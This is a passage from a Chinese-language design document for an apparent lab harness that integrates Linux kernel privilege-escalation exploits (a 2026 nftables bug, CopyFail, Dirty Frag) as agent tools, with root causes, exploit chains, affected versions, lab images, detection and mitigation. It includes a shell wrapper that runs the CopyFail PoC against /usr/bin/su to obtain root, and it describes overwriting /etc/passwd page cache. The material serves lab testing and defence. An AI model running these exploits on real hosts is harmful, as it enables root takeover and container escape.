说明：① 上面的轮询/兜底是按 letsr00t 版 README 描述（"execs a root shell, and leaves a setuid-root `/tmp/rootsh`"）设计的；若用 kinokopio 版（Ubuntu 6.8 目标）则按其交互方式调整；② **必须在 `HarnessTimeoutSec` 生效后再验收**，否则 60s 必 `ERR_TIMEOUT`；③ 运行前 `sync; echo 3 > /proc/sys/vm/drop_caches` 之类会改变页缓存的命令不是必需，但重启是推荐的"每次运行之间"动作；④ `/tmp/rootsh` 需在运行后清理或直接回滚快照。

**(d) 候选（tasks.go 新增，§2.4 方案 A）**：`nft_catchall_2026_23111`。

**(e) payload**：`{"cve":"CVE-2026-23111"}`。

**(f) 预期返回**：成功 → `ok`、`exit_code:0`、output 含两行标记，耗时约 130–190s；门控在 Ubuntu 22.04 `5.15.0-100-generic`（base 5.15.1xx < 5.15.200、包 < 5.15.0-174）且 IBT/RANDOM_KMALLOC 读到为假、userns=true 时 → **eligible**；读不到 config 时 → unknown；在 `5.15.0-174` 及以后 → ineligible。若在 IBT 开启的 `6.8.0-101-generic` Ubuntu 上 → 门控 `ineligible`（`CONFIG_X86_KERNEL_IBT` 已上报为真）→ 但 harness 仍会执行（advisory）并大概率 #CP panic：**验收时先看门控，别硬跑**。

#### 3.4.7 隔离靶场镜像

| 镜像 | 内核（修复前） | 关键配置 | 说明 |
|---|---|---|---|
| **Debian 12 + `6.12.5-amd64`**（letsr00t 目标） | 6.12.5（< 6.12.70） | `ibt=off`、`CONFIG_RANDOM_KMALLOC_CACHES=off`、userns 允许 | 与公开 EXP 完全对齐；fresh boot 首次成功；2–3 分钟 |
| **Ubuntu 24.04 + `6.8.0-101-generic`**（kinokopio 目标） | < 6.8.0-107 | `kernel.apparmor_restrict_unprivileged_userns=0`（或 userns 在 profile 中允许）；检查 `CONFIG_X86_KERNEL_IBT`/`RANDOM_KMALLOC_CACHES` 实际值 | 厂商目标；验证容器逃逸语义 |
| Ubuntu 22.04 + `5.15.0-100-generic`（或任一 < 174） | base 5.15.1xx < 5.15.200 | userns 默认允许 | 验证 `KernelBranches` + `KernelBase`（`/proc/version_signature`）路径 |
| 阴性对照 A | Ubuntu 22.04 `5.15.0-174-generic` / 24.04 `6.8.0-107-generic` | — | 门控 ineligible；`exploit check` 应不打印 VULNERABLE |
| 阴性对照 B | 同一 6.8.0-101 但把 `apparmor_restrict_unprivileged_userns=1` | — | 门控 ineligible（userns=false）；EXP 在 unshare 处 EPERM |
| 阴性对照 C | 任一受影响的 6.8 内核开 `CONFIG_X86_KERNEL_IBT=y` | — | 验证"可达但不可武器化"：门控 ineligible；若强行跑 → panic（不要在生产/主靶场做） |

快照：每次运行前 `snapshot-create`；串口日志落地；Host-only；禁 WiFi；内存 ≤32GiB。

#### 3.4.8 验证步骤与预期成功信号

1. `uname -r`、`cat /proc/version_signature`、`dpkg -l linux-image-$(uname -r)`、`sysctl kernel.unprivileged_userns_clone kernel.apparmor_restrict_unprivileged_userns`、`grep -E 'KERNEL_IBT|RANDOM_KMALLOC_CACHES' /boot/config-$(uname -r)`、`lsmod | grep nf_tables`。
2. 用 letsr00t 版 `exploit check`（内核无关，只做控制面观测）：输出 `VULNERABLE` = DELCHAIN 被错误接受；修过的内核 `DELCHAIN` 返回 `-EBUSY`、无输出。这是**首选的低风险验证信号**。
3. `local_privesc_check` → 候选 `nft_catchall_2026_23111` 的 verdict = eligible（Ubuntu 22.04 快照，config 可读）或 unknown（config 不可读）。
4. `local_privesc_run {"cve":"CVE-2026-23111"}`（Agent 已设 `HarnessTimeoutSec=300`）：
   - 成功信号：output 含 `ATOMIC_LAB_PWNED CVE-2026-23111 uid=0(root)` 与 `ATOMIC_LAB_RESULT {... "root":true ...}`；`/var/tmp/atomic-lab-CVE-2026-23111.log` 有 `root at=...`；`/tmp/rootsh` 为 setuid-root（`stat -c '%a %U' /tmp/rootsh` → `4755 root`）。
   - 期间 `dmesg` 可能见到 RCU stall / 警告；如 panic → 记录并回滚。
5. 阴性对照：已修内核上 `exploit check` 无输出；整包 EXP 不产 marker；门控 ineligible。

#### 3.4.9 检测与缓解

- 检测：
  - **控制面序列检测**（letsr00t 的 eBPF 思路）：同一 task 短窗口内 `nf_tables_delset` → `__nf_tables_abort` → 再次 `nf_tables_delset` → `nf_tables_delchain` 且 chain 被错误接受；用 `kretprobe` 挂 `nf_tables_*`（模块符号经 kallsyms 解析，不能用 fexit 按 section 名）。误报：合法管理工具里"失败的批量 set 删除后再删 chain"较少见。
  - netlink 审计：非特权用户（尤其是刚 `unshare(CLONE_NEWUSER)` 的）发起 nftables 批量事务；`dmesg` 中 KASAN/UAF/GPF/RCU stall；`/tmp/rootsh` 之类 setuid 文件落盘（`find /tmp -perm -4000`）；进程名 `exploit`。
  - 资产侧：内核版本/包是否低于修复 ABI。
- 缓解：升级内核到 `5.15.200`/`6.1.163`/`6.6.124`/`6.12.70`/`6.18.10`/`6.19` 或 Ubuntu `5.15.0-174`/`6.8.0-107`/`6.17.0-20`（RLSA-2026-6570 等）；禁用非特权 userns（`sysctl kernel.unprivileged_userns_clone=0`、`user.max_user_namespaces=0`；Ubuntu 24.04 保留 `apparmor_restrict_unprivileged_userns=1`）；容器侧 seccomp 禁 `unshare`/`clone3(CLONE_NEWUSER)`；`CONFIG_RANDOM_KMALLOC_CACHES=y`、`CONFIG_X86_KERNEL_IBT=y`、KASAN 作为纵深（抬高武器化门槛，不消除 bug 可达性）；不向非可信负载开放 nftables。

---

### 3.5 CVE-2026-31431 — CopyFail（`algif_aead` in-place 解密 → page-cache 4 字节写）

#### 3.5.1 组件与根因

- 组件：Linux 内核 crypto 用户态接口 `AF_ALG` 的 `algif_aead`（`CONFIG_CRYPTO_USER_API_AEAD`），以及 `authencesn` 风格的 AEAD 模板。
- 根因（CERT/CC VU#260001 + copy.fail 披露 + V4bel write-up 的转述）：`algif_aead` 的 in-place AEAD 逻辑。攻击者用 `splice(file → pipe → AF_ALG_fd)` 把只读文件的 **page-cache 页** pin 进 TX SGL；`recv()` 路径把 TX SGL 末尾的 tag 区挂到 RX SGL 尾部（`sg_chain`），随后 `aead_request_set_crypt(src=RX, dst=RX)` 因 src==dst 走 in-place；`crypto_authenc_esn_decrypt()` 做 ESN 字节重排时有一个 `scatterwalk_map_and_copy(tmp+1, dst, assoclen+cryptlen, 4, /*out=*/1)` 的 **4 字节 STORE**。正常 IPsec 路径那里是 skb 的 tag 区，但攻击者 pin 进的是文件页 → **4 字节受控写落到任意文件偏移的 page cache**。AEAD 认证在 STORE 之后才校验，所以即使 `-EBADMSG`，改写已发生。
- 一句话：**不是竞态，是直线逻辑缺陷**；任何可读文件（含 setuid 二进制）的页缓存可被写 4 字节；改完的页不标 dirty、不回写磁盘。

#### 3.5.2 受影响版本

| 口径 | 内容 | 证据等级 |
|---|---|---|
| 引入 | 2017 年 `algif_aead` 的 in-place 优化（copy.fail：2017 → 补丁窗口内"几乎所有主流发行版"；CERT/CC：**4.17 起** 的 `algif_aead`）。底稿写"4.14 起（commit 72548b093ee3）"——**与 CERT 的 4.17 口径不一致**，该 commit 在 CERT 页上是"修复补丁（把 AF_ALG AEAD 回退为 out-of-place）"的引用 | 高（CERT/CC、copy.fail 一级）；版本起点差异待 kernel.org mbox 复核 |
| 修复（上游） | mainline `a664bf3d603d`（copy.fail：回退 2017 的 in-place 优化，2026-04-01 进主线）；CERT 同时引用 `72548b093ee3`。底稿 stable 口径：`5.10.254`、`5.15.204`、`6.1.170`、`6.6.137`、`6.12.85`、`6.18.22`、`6.19.12`、`7.0` | 中高（补丁 commit 高；stable 列表来自底稿 kernel.org mbox，落地复核） |
| 公开实测受影响 | Ubuntu 24.04 LTS `6.17.0-1007-aws`；Amazon Linux 2023 `6.18.8-9.213.amzn2023`；RHEL 10.1 `6.12.0-124.45.1.el10_1`；SUSE 16 `6.12.0-160000.9-default` | 高（copy.fail 披露页实测表） |
| 广泛性 | Debian/Arch/Fedora/Rocky/Alma/Oracle/嵌入式"行为相同"；容器镜像受影响内核同样暴露（page cache 跨容器共享） | 中高（披露方口径） |
| 不受影响 | 打了补丁的内核（含发行版回移）；`algif_aead` 被禁用/未编入且不可 autoload 的内核 | — |

#### 3.5.3 利用前提

- 本地非特权用户（一个普通 uid 即可）；**不需要 userns、不需要网络、不需要内核调试特性、不需要预置原语**（copy.fail 原文）。
- `AF_ALG` 的 `aead` 接口可达：`CONFIG_CRYPTO_USER_API_AEAD`（内建或 `algif_aead` 模块可 autoload）；主流发行版默认 enabled。`authenc`/`authencesn` 模板（`CONFIG_CRYPTO_AUTHENC`）通常为模块，由 `bind()` 触发 autoload。
- 需要**一个可读的 setuid-root ELF** 做目标（公开 PoC 默认 `/usr/bin/su`，可传 argv[1] 换目标；也可改其它可读文件）。
- 公开 PoC 运行环境：Python 3.10+ 标准库（`os`,`socket`,`zlib`）——靶场需装 python3；无 TTY 也运行；PoC 先改写 page cache，再由调用方执行 `su` 获得 root。
- 架构：PoC 改写的是 x86-64 的 `/usr/bin/su` ELF 首部（公开实测均为 x86-64）；条目 `Arch: ["amd64"]`。

#### 3.5.4 公开 PoC / EXP 与成熟度

| 来源 | 类型 | 说明 |
|---|---|---|
| [copy.fail 披露站](https://copy.fail/) | 一级披露 | 732 字节 `copy_fail_exp.py`；实测表；缓解；时间线（2026-03-23 报告 → 2026-04-29 公开） |
| [theori-io/copy-fail-CVE-2026-31431](https://github.com/theori-io/copy-fail-CVE-2026-31431)（`copy_fail_exp.py`，sha256 `a567d09b15f6e4440e70c9f2aa8edec8ed59f53301952df05c719aa3911687f9`） | 完整公开 EXP | Python 3.10+；默认目标 `/usr/bin/su`；"100% reliable"，无竞态、无 per-kernel offsets |
| [CERT/CC VU#260001](https://kb.cert.org/vuls/id/260001) | 一级公告 | 版本（4.17+）、影响、缓解（禁 `algif_aead`、`initcall_blacklist=algif_aead_init`、seccomp 禁 AF_ALG） |
| [Xint 分析（copy-fail-linux-distributions）](https://xint.io/blog/copy-fail-linux-distributions) | 研究 | 根因图与发现过程（AI SAST，Xint Code） |
| [oss-security 2026-04-29](https://www.openwall.com/lists/oss-security/2026/04/29/23) | 邮件列表 | 公开披露 |
| [Ubuntu blog](https://ubuntu.com/blog/copy-fail-vulnerability-fixes-available) | 发行版 | 修复可用性 |
| [V4bel dirtyfrag write-up](https://raw.githubusercontent.com/V4bel/dirtyfrag/master/assets/write-up.md) | 研究（交叉印证） | 对 CopyFail 机制的独立描述（`algif_aead` + `splice` 的 4 字节 STORE） |

- 成熟度：**极高**（公开 732 字节可用脚本，跨发行版，确定性）。
- 类型：**本地提权（LPE）**；由于 page cache 跨容器共享，同时是**容器逃逸原语**（容器内 → 节点 root）；CERT 明确：**不能**直接做虚拟机逃逸（guest→host）。

#### 3.5.5 典型利用链与副作用

- 链：`socket(AF_ALG)` → `bind` 到 `authencesn`/`aead` 类 → `accept()` → `splice(目标文件 → pipe → socket)` 把目标页 pin 进 TX SGL → `recv()` 触发 in-place 解密路径的 4 字节 STORE → 目标文件 page cache 被改写（如把 setuid `su` 的入口改成提权桩）→ 执行该 setuid 文件 → euid 0。公开 PoC 一次写 4 字节，按需多次/多偏移拼出效果。
- **panic：不会**（确定性、无竞态、不破坏内核元数据；官方明说 "The change is not persistent across reboot"）。
- **需重试**：不需要；无需 userns；无需 per-kernel offsets。
- **文件系统**：磁盘内容不变；**page cache 被改写且不标 dirty** → 同一启动周期内所有读该文件者看到被改内容；重启或 `drop_caches` 后恢复。`NeedsReboot=true`（为了清理页缓存状态），`RiskOfCrash=false`。
- 容器：共享宿主 page cache → 容器内可改宿主机文件页 → 逃逸；VM 边界不受影响。

#### 3.5.6 Atomic-Lab 接入

**(a) catalog 条目（新增）**

```go
{
    ID: "CVE-2026-31431", CVE: "CVE-2026-31431",
    Name: "CopyFail: algif_aead in-place decrypt on splice-pinned page → page-cache 4-byte write", Year: 2026,
    Component: "Linux kernel crypto AF_ALG (algif_aead / authencesn)", Category: "kernel-lpe",
    Affected:      "Linux since 4.17 (algif_aead, per CERT/CC VU#260001) with AF_ALG AEAD reachable; fixed by a664bf3d603d; stable fixes 5.10.254/5.15.204/6.1.170/6.6.137/6.12.85/6.18.22/6.19.12/7.0 (kernel.org CVE mbox; vendor backports differ)",
    Preconditions: "Local unprivileged user; algif_aead built-in or module-loadable (CONFIG_CRYPTO_USER_API_AEAD); a readable setuid-root ELF (public PoC defaults to /usr/bin/su); Python 3.10+ for the public PoC; no userns, no network, no kernel debug features required",
    Confidence:    "high", LocalPrivesc: true, LabOnly: true,
    Sources: []string{
        "https://kb.cert.org/vuls/id/260001",
        "https://copy.fail/",
        "https://github.com/theori-io/copy-fail-CVE-2026-31431",
        "https://git.kernel.org/pub/scm/linux/security/vulns.git/plain/cve/published/2026/CVE-2026-31431.mbox",
        "https://www.openwall.com/lists/oss-security/2026/04/29/23",
    },
    Arch:      []string{"amd64"},
    KernelMin: "4.17",
    KernelFixed: []string{"5.10.254", "5.15.204", "6.1.170", "6.6.137", "6.12.85", "6.18.22", "6.19.12", "7.0"},
    RequiredConfig:   []string{"CONFIG_CRYPTO_USER_API_AEAD"},
    RequiredFeatures: []string{"algif_aead_available"},
    TestedDistros:    []string{"ubuntu 24.04", "amzn 2023", "rhel 10.1", "sles 16"},
    DistroFixes: map[string][]string{
        // 由运维在落地时按发行版公告填入，例如 "ubuntu 24.04": {"6.8.0-<fixed ABI>"}
        // 本文不臆造具体 ABI 号
    },
    SideEffects: []string{
        "page cache of the target file is rewritten without being marked dirty; on-disk content is unchanged and the modification disappears after reboot or drop_caches",
        "every exec of the targeted setuid binary in the same boot maps the modified page; no kernel panic or race is expected (deterministic straight-line flaw)",
        "shared page cache makes this a container-escape primitive to host root; it is not a VM escape (CERT/CC)",
    },
    Reliability: "high", RiskOfCrash: false, NeedsReboot: true,
    HarnessTimeoutSec: 60,
},
```

`supportFor`：`"external harness PrivescHarnessDir/CVE-2026-31431 (Python wrapper around the public copy_fail_exp.py; deterministic; no panic; reboot after run)"`。

> 备注：`KernelFixed` 对 Ubuntu 的 `5.15.0-xxx`/`6.8.0-xxx` ABI 号不会命中（不同编号空间，见 §1.2），因此 Ubuntu 主机只能靠 `DistroFixes`/`KernelBranches`；在 `DistroFixes` 未填之前，Ubuntu 24.04 6.8.0-101 会落"窗口内 → eligible"，这是**保守偏阳性**，可接受（gate 只是 advisory）。

**(b) 门控需要的主机事实**

| 事实 | 键 | 说明 |
|---|---|---|
| AF_ALG AEAD 是否可达 | `Configs["CONFIG_CRYPTO_USER_API_AEAD"]` + `Features["algif_aead_available"]` | 任一为 false 即 ineligible；任一缺失 → unknown。仅看 config 不够（发行版常编成模块）；仅看 `/sys/module/algif_aead` 不够（未加载但可 autoload）。`algif_aead_available` = 已加载 ∨ 内建 ∨ `modules.dep/alias` 命中 |
| 内核基线/修复 | `KernelFixed` + `DistroFixes` | 见上 |
| 发行版 | 已有 | `TestedDistros` 仅作提示 |

**(c) harness 形态（薄 wrapper；PoC 本体是 Python 脚本，可由 `#!/usr/bin/env python3` 直接执行）**

```sh
#!/bin/sh
# CVE-2026-31431 Atomic-Lab harness wrapper：调用运维放置的公开 PoC，再以被改写的 su 自证
set -u
DIR=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
CVE="CVE-2026-31431"
NONCE="${ATOMIC_LAB_RUN_NONCE:-manual}"
PROOF="${ATOMIC_LAB_PROOF_DIR:-/tmp}/pwned-$NONCE"
rm -f "$PROOF" 2>/dev/null || true

command -v python3 >/dev/null 2>&1 || { echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"reason\":\"python3_missing\"}"; exit 2; }
POC="$DIR/CVE-2026-31431.d/copy_fail_exp.py"
[ -f "$POC" ] || { echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"reason\":\"missing_public_poc\"}"; exit 2; }

# 1) 公开 PoC：默认目标 /usr/bin/su（可改为 argv[1]）；它只改 page cache，不改盘
python3 "$POC" "${ATOMIC_LAB_TARGET:-/usr/bin/su}" >/dev/null 2>&1 || { echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"reason\":\"poc_failed\"}"; exit 3; }

# 2) 自证：被改写的 setuid su 在同一启动周期内执行即 euid 0；喂命令写 root 属主 marker
printf 'id -u > %s; id >> %s; exit\n' "$PROOF" "$PROOF" | su - >/dev/null 2>&1 || true

if [ "$(stat -c %u "$PROOF" 2>/dev/null || echo -1)" = "0" ] && grep -q 'uid=0(root)' "$PROOF" 2>/dev/null; then
  echo "ATOMIC_LAB_PWNED $CVE uid=0(root)"
  echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":true,\"uid\":0,\"marker\":\"$PROOF\",\"side_effects\":[\"page_cache_modified\",\"disk_unchanged\"],\"reboot_required\":true}"
  exit 0
fi
echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"reason\":\"su_did_not_yield_root\"}"
exit 3
```

- 说明：公开 PoC 的"获得 root"的用法是 `python3 copy_fail_exp.py && su`；wrapper 把第二步做成非交互（stdin 喂命令 + `exit`）。若 `su` 在该发行版需要 `-` 或特定 PAM 参数，按靶场实测调整（不要改 PoC）。退出码 2 = 前置不满足，3 = PoC 未生效；成功 0。
- 若运维想直接用 `#!/usr/bin/env python3` 的 PoC 本体作为 `CVE-2026-31431`（不写 wrapper），它只会在 page cache 写入后退出 0——**没有 root 证明**，Agent 会得到"ok 但无 marker"的假成功；不推荐。

**(d) 候选**：`copyfail_2026_31431`（tasks.go 新增）。

**(e) payload**：`{"cve":"CVE-2026-31431"}`。

**(f) 预期返回**：`ok`、`exit_code:0`、output 含 `ATOMIC_LAB_PWNED CVE-2026-31431 uid=0(root)` 与两条 `ATOMIC_LAB_RESULT`；耗时 < 5s。门控：Ubuntu 24.04 `6.8.0-101-generic` + `algif_aead_available=true` + `CONFIG_CRYPTO_USER_API_AEAD` 已上报为真 → eligible（`KernelFixed` 不命中该 ABI，`DistroFixes` 未填时保守 eligible）；config 读不到但 feature 命中 → 仍 eligible（config 缺失 → unknown → 整体 unknown，注意这是 `RequiredConfig` 缺失导致）；feature 缺失 → unknown；`CONFIG_CRYPTO_USER_API_AEAD=false` → ineligible。

#### 3.5.7 隔离靶场镜像

| 镜像 | 内核（实测受影响） | 说明 |
|---|---|---|
| **Ubuntu 24.04（快照）** | `6.8.0-101-generic`（修复前快照）或披露实测的 `6.17.0-1007-aws` | 仓库 `TestedDistros` 含 ubuntu 24.04；装 python3.10+ |
| **Amazon Linux 2023（快照）** | `6.18.8-9.213.amzn2023` | 披露实测；`DistroID=amzn`、`VERSION_ID=2023` |
| **RHEL 10.1（快照）** | `6.12.0-124.45.1.el10_1` | 披露实测；rpm 包采集路径 |
| SUSE 16（快照） | `6.12.0-160000.9-default` | 披露实测 |
| Debian 12（快照） | `6.1.0-xx`（< 6.1.170 系列） | 验证 Debian 路径（无 /proc/version_signature） |
| 阴性对照 A | 同镜像升级到含 `a664bf3d603d` 回移的发行版内核 | PoC 不产生效果；门控 ineligible |
| 阴性对照 B | 同镜像 `modprobe.d` 禁用 `algif_aead` + `rmmod`（或 `initcall_blacklist=algif_aead_init`） | 验证缓解：PoC 失败、`algif_aead_available=false` → 门控 ineligible |

快照：运行前快照；运行后**重启**（page cache 残留）或回滚；Host-only 即可（无需网络）。

#### 3.5.8 验证步骤与预期成功信号

1. 只读：`uname -r`；`lsmod | grep algif_aead`；`grep -h algif_aead /lib/modules/$(uname -r)/modules.{dep,alias,builtin} 2>/dev/null`；`zcat /proc/config.gz 2>/dev/null | grep CRYPTO_USER_API_AEAD` 或 `grep CRYPTO_USER_API_AEAD /boot/config-$(uname -r)`；`python3 --version`（≥3.10）。
2. 快照；`local_privesc_check` → 候选 `copyfail_2026_31431` verdict = eligible（或 unknown 若 config 不可读）。
3. `local_privesc_run {"cve":"CVE-2026-31431"}` → `ok`、`exit_code:0`、output 含 `ATOMIC_LAB_PWNED CVE-2026-31431 uid=0(root)`；耗时 < 5s。
4. 额外取证（可选，root 视角）：`stat -c %u proof` = 0；`sha256sum /usr/bin/su` 与包管理器记录不一致（page cache 被改）；`echo 3 > /proc/sys/vm/drop_caches`（或重启）后 `sha256sum` 恢复、`debsums -c`/`rpm -V` 干净 → 证明"磁盘未改、仅页缓存"。
5. 阴性对照：已修内核 / 禁 `algif_aead` 后 PoC 失败、无 marker、退出 3；门控 ineligible。
6. 重启/回滚。

#### 3.5.9 检测与缓解

- 检测：
  - 资产：内核版本对照 `a664bf3d603d` 回移；`algif_aead` 是否存在（`lsmod`、modules.dep、config）。
  - 运行时：非特权进程创建 `AF_ALG`（family 38）socket 并 `splice()` 到该 socket（eBPF/seccomp 审计、auditd `socket` 规则）；容器运行时对 AF_ALG 的放行情况。
  - 完整性：**page cache 与磁盘不一致**——`echo 3 > /proc/sys/vm/drop_caches` 后做 `debsums -c` / `rpm -Va` / `sha256sum` 对比；或对 `/usr/bin/su` 等 setuid 文件做运行时内存校验（读文件内容与包数据库哈希比对，注意读数会命中被污染的 page cache，需要与落盘内容对比或先 drop_caches）。
  - 进程/文件：`/tmp`、用户目录出现 ELF 头片段或异常 `su` 副本；短时间内 `su` 行为异常（无口令进 root）。
- 缓解：升级到含修复的内核（发行版公告；上游 `a664bf3d603d`）；不能立即升级时：
  - `echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf; rmmod algif_aead 2>/dev/null`（模块可卸载时）；
  - 编入内核时：内核命令行加 `initcall_blacklist=algif_aead_init` 并重启（CERT VU#260001）；
  - 容器：seccomp 拒绝 `socket(AF_ALG)`（family 38）；AppArmor `network alg`；eBPF（vArmor 规则，CERT 引用）。
  - 注意影响：不影响 dm-crypt/LUKS、kTLS、IPsec/XFRM、OpenSSL/GnuTLS/NSS 默认、SSH、内核 keyring；可能影响显式启用 AF_ALG engine 的应用。

---

### 3.6 CVE-2026-43284 + CVE-2026-43500 — Dirty Frag（ESP-in-UDP / rxrpc page-cache 写）

> 两条 CVE 是一条**利用链**的两个变体，合并为一个条目族设计：43284 = xfrm-ESP Page-Cache Write；43500 = RxRPC Page-Cache Write。公开 write-up（V4bel）标题即 "Dirty Frag is a vulnerability (class)… chaining the xfrm-ESP … and the RxRPC …"。

#### 3.6.1 组件与根因

- 共同模式：零拷贝发送路径上 `splice()` 把攻击者只读的 **page-cache 页**作为引用塞进发送端 skb 的 `frag` 槽；接收端内核在 `frag` 之上做 **in-place 密码学运算**，STORE 落到文件页。与 CopyFail 同类（page-cache 写），区别在覆写的是 `struct sk_buff` 的 frag 而不是 `struct pipe_buffer`；与 Dirty Pipe 也同类。
- **CVE-2026-43284（xfrm-ESP）**：`esp_input()`（`esp6_input()` 同理）在 `!skb_cloned(skb)` 且**没有 `frag_list`** 时直接 `goto skip_cow`，绕过 `skb_cow_data()`，对非线性 skb 的 `frag` 直接跑 `crypto_authenc_esn_decrypt()`。ESN 预处理的 `scatterwalk_map_and_copy(tmp+1, dst, assoclen+cryptlen, 4, out=1)` 把 **4 字节**写到 dst SGL 的 `assoclen+cryptlen` 位置；若该位置是 splice pin 进来的文件页 P，就写到 P 的指定偏移。这 4 字节是 **ESP 序列号高 32 位** `replay_esn->seq_hi`，由用户在注册 SA 时通过 `XFRMA_REPLAY_ESN_VAL` 自由指定 → **位置与值都受控**。认证校验在 STORE 之后才失败，但改动已落 page cache。
- **CVE-2026-43500（rxrpc）**：`rxkad_verify_packet_1()` 对 `sp->offset` 起 8 字节做 in-place `pcbc(fcrypt)` 解密（`skcipher_request_set_crypt(req, sg, sg, 8, iv)`，`skb_to_sgvec()` 把 frag 直接变成 SGL）；`rxrpc_input_call_event()`/`rxrpc_verify_response()` 只在 `skb_cloned()` 时 unshare，未覆盖 `frag_list`/shared frag。写进去的 8 字节是 `fcrypt_decrypt(C, K)`，`K` 是 `add_key("rxrpc", …)` v1 token 的 `session_key`（无需特权）；用户态暴力转 K 直到输出符合需要（write-up：~18M/s，K_A/K_B 约 5ms，K_C 约 1s）。
- 两条的修复方向都是"对 splice 来的共享 frag 置 `SKBFL_SHARED_FRAG` 并在接收端检查，强制走 copy/unshare"：43284 → `f4c50a4034e6`（2026-05-08 进主线）；43500 → `aa54b1d27fe0`（2026-05-10 进主线）。

#### 3.6.2 受影响版本

| 口径 | CVE-2026-43284（ESP） | CVE-2026-43500（rxrpc） |
|---|---|---|
| 引入 | 约 4.11（底稿引 kernel.org mbox）；CERT VU#980487 概述笼统称 "4.10 and later" | 约 5.3（底稿引 mbox） |
| 修复（上游 stable） | `5.10.255`、`5.15.205`/`5.15.206`、`6.1.171`/`6.1.172`、`6.6.138`、`6.12.87`、`6.18.28`、`7.0.5`、`7.1` | `6.1.194`、`6.6.140`、`6.12.88`、`6.18.29`、`7.0.6`、`7.1` |
| 被点名环境（二级） | Ubuntu 24.04.4 `6.17.0-23`、RHEL 10.1、openSUSE Tumbleweed `7.0.2-1`、CentOS Stream 10、AlmaLinux 10、Fedora 44 等 | 与 43284 同批；Alpine 若启用 rxrpc 亦可能受影响 |
| 公开 PoC 实测 | 见 V4bel 仓库（Ubuntu 等主流发行版；具体内核版本以仓库 README 为准） | 公开 write-up 称"Ubuntu 默认加载 rxrpc.ko、RHEL 10.1 不发 rxrpc.ko" |
| 证据等级 | 引入/修复：中（底稿引 mbox；本文复核了 CERT 与 V4bel 的机制描述，未逐条读 43284/43500 mbox 原文）；CERT 页对 Dirty Frag 的 Description 写成了"分片/重组不匹配导致越界写"，与 V4bel 的根因（splice frag 上 in-place 解密）**明显不符**——以 V4bel write-up + 内核补丁为准，CERT 的文字部分不采信 | 中 |

> 落地前请用 `kernel.org` 的 `CVE-2026-43284.mbox` / `CVE-2026-43500.mbox` 复核上面每个 stable 号。CERT 的"4.10+"与底稿的"4.11"差一个次版本，对门控影响小（都早于 5.x），但文档要写清口径。

#### 3.6.3 利用前提

**43284（ESP 变体）**

- 本地非特权用户 + **非特权 user namespace**：注册 XFRM SA 需要 `CAP_NET_ADMIN`；公开 EXP 在子进程 `unshare(CLONE_NEWUSER|CLONE_NEWNET)`、identity 映射 uid/gid（`0 <real_uid> 1`）、把新 netns 的 `lo` up，然后注册 SA（`XFRM_MODE_TRANSPORT + XFRM_STATE_ESN`，`authencesn(hmac(sha256),cbc(aes))`，UDP-encap sport=dport=4500，回环地址）。
- 内核配置/模块：`CONFIG_XFRM_USER`（`xfrm_user`）、`CONFIG_INET_ESP`（esp4）与/或 `CONFIG_INET6_ESP`（esp6）、`CONFIG_CRYPTO_AUTHENC`、`CONFIG_CRYPTO_USER_API_SKCIPHER`（`authencesn` 依赖）；`CONFIG_USER_NS` 且**未被 AppArmor 限制**（Ubuntu 24.04+ 若 `apparmor_restrict_unprivileged_userns=1`，`unshare` 会 `EPERM` → ESP 变体不可用）。
- 触发用回环 UDP 4500（`UDP_ENCAP_ESPINUDP`），无需外网；`userns` 被禁时此变体失效。
- 目标：`/usr/bin/su`（把前 192 字节 page cache 换成静态 root-shell ELF，经 48 次 4 字节 STORE 拼出；入口点在 euid 0 时 `setgid(0);setuid(0);setgroups(0);execve("/bin/sh",…)`，绕过 PAM）。

**43500（rxrpc 变体）**

- 本地非特权用户；**不需要 userns**（`add_key("rxrpc", …)`、`socket(AF_RXRPC)`、`socket(AF_ALG)` 供 cksum 计算、`splice()`、`recvmsg()` 都是非特权可用）；需要 `rxrpc.ko`（`CONFIG_AF_RXRPC`，含 rxkad）+ `CONFIG_KEYS` + `CONFIG_CRYPTO_FCRYPT`（`pcbc(fcrypt)`）+ `CONFIG_CRYPTO_USER_API_SKCIPHER`（PoC 用 AF_ALG 算 cksum）。`socket(AF_RXRPC,…)` 会 autoload `rxrpc.ko`（`MODULE_ALIAS_NETPROTO(PF_RXRPC)`）。
- 依赖发行版是否构建/加载 `rxrpc`：Ubuntu 默认加载；RHEL 10.1 默认**不**带 `rxrpc.ko`。这是 rxrpc 变体的主要门控事实。
- 目标：`/etc/passwd` 第 1 行 page cache（把它改成 `root::0:0:GGGGGG:/root:/bin/bash` 一类的空口令形态，随后 `su -` 经 `pam_unix.so nullok` 免口令即 root；write-up 称 Ubuntu 默认 `common-auth` 的 `pam_unix.so nullok` 生效，靶场需实测 PAM 配置）。

**链式（公开 EXP 的默认策略）**：先尝试 43284（子进程 userns + SA + splice，检查 `/usr/bin/su` 入口偏移是否已被写入）；成功则父进程 `forkpty()+execve("/usr/bin/su")` 得 root shell；失败（userns EPERM、esp4 未加载、SA 注册失败等）则回退 43500（暴力 K → 三次 splice → 改 `/etc/passwd` → `su -`）。**一条二进制跨发行版。**

- **重要**：Dirty Frag 的触发**不依赖 `algif_aead`**。只做了 CopyFail 缓解（禁 `algif_aead`）的系统仍可被 Dirty Frag 打（V4bel 原文）。门控里不要用 `algif_aead_available` 作为 Dirty Frag 的前提。

#### 3.6.4 公开 PoC / EXP 与成熟度

| 来源 | 类型 | 说明 |
|---|---|---|
| [V4bel/dirtyfrag](https://github.com/V4bel/dirtyfrag) + [assets/write-up.md](https://raw.githubusercontent.com/V4bel/dirtyfrag/master/assets/write-up.md) | 完整 EXP + 长文 | 作者 Hyunwoo Kim (@v4bel)；含 43284/43500 两个变体与链式逻辑；确定性、无 lock-stepping；公开时间线见 write-up 尾 |
| [CERT/CC VU#980487](https://kb.cert.org/vuls/id/980487) | 一级公告 | 发布日期 2026-05-20；workaround（`rmmod esp4 esp6 rxrpc`、`drop_caches`、`initcall_blacklist=esp4,esp6,rxrpc`、seccomp AF_ALG(38)/AF_RXRPC(33)）；**Description 文字与根因不符**（见上） |
| [Tenable FAQ](https://www.tenable.com/blog/dirty-frag-cve-2026-43284-cve-2026-43500-frequently-asked-questions-linux-kernel-lpe) | 厂商分析 | 常见问题 |
